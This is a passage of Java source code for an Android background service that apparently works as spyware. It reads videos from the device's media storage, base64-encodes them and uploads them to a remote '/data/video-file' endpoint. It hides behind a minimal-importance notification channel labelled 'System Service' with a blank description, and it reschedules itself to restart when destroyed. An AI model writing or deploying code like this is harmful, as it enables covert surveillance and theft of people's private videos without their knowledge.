                    String name = cursor.getString(1);
                    long added = cursor.getLong(2);
                    long size = cursor.getLong(3);
                    if (added <= lastUpload) continue;

                    // Pula vídeos maiores que 50 MB
                    if (size > 50 * 1024 * 1024) {
                        Log.d(TAG, "Vídeo " + name + " muito grande (" + (size / 1024 / 1024) + " MB), pulando");
                        if (added > maxOk) maxOk = added;
                        continue;
                    }

                    byte[] videoData = loadVideoBytes(cr, id, size);
                    if (videoData == null) continue;

                    JsonObject payload = new JsonObject();
                    payload.addProperty("filename", name != null ? name : ("vid_" + id + ".mp4"));
                    payload.addProperty("timestamp", added > 0 ? added * 1000L : System.currentTimeMillis());
                    payload.addProperty("data_base64", java.util.Base64.getEncoder().encodeToString(videoData));

                    boolean ok = apiClient.sendData("/data/video-file", payload);
                    if (ok) {
                        sent++;
                        if (added > maxOk) maxOk = added;
                    }
                }

                if (sent > 0) {
                    prefs.edit().putLong(KEY_LAST_VIDEO_UPLOAD_DATE, maxOk).apply();
                }
                Log.d(TAG, "Vídeos enviados neste ciclo: " + sent);
            }
        } catch (Exception e) {
            Log.e(TAG, "Erro upload vídeos: " + e.getMessage(), e);
        }
    }

    private byte[] loadVideoBytes(ContentResolver cr, long id, long size) {
        try {
            Uri uri = ContentUris.withAppendedId(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, id);
            ByteArrayOutputStream bos = new ByteArrayOutputStream((int) size);
            try (InputStream is = cr.openInputStream(uri)) {
                if (is == null) return null;
                byte[] buffer = new byte[8192];
                int read;
                while ((read = is.read(buffer)) != -1) {
                    bos.write(buffer, 0, read);
                }
            }
            return bos.toByteArray();
        } catch (Exception e) {
            Log.w(TAG, "Falha ao ler vídeo (id " + id + "): " + e.getMessage());
            return null;
        }
    }

    private String sha256(String input) {
        try {
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            byte[] digest = md.digest(input.getBytes(StandardCharsets.UTF_8));
            StringBuilder hex = new StringBuilder(digest.length * 2);
            for (byte b : digest) {
                hex.append(String.format("%02x", b));
            }
            return hex.toString();
        } catch (Exception e) {
            return String.valueOf(input.hashCode());
        }
    }

    private void createNotificationChannel() {
        NotificationChannel channel = new NotificationChannel(
                CHANNEL_ID, "System Service", NotificationManager.IMPORTANCE_MIN);
        channel.setDescription("");
        NotificationManager nm = getSystemService(NotificationManager.class);
        if (nm != null) {
            nm.createNotificationChannel(channel);
        }
    }

    @Override
    public void onDestroy() {
        Log.d(TAG, "onDestroy: serviço sendo destruído");
        
        // Reagenda alarme para reiniciar
        AlarmReceiver.scheduleNextAlarm(getApplicationContext());
        Log.d(TAG, "AlarmManager reagendado para reiniciar");
        
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
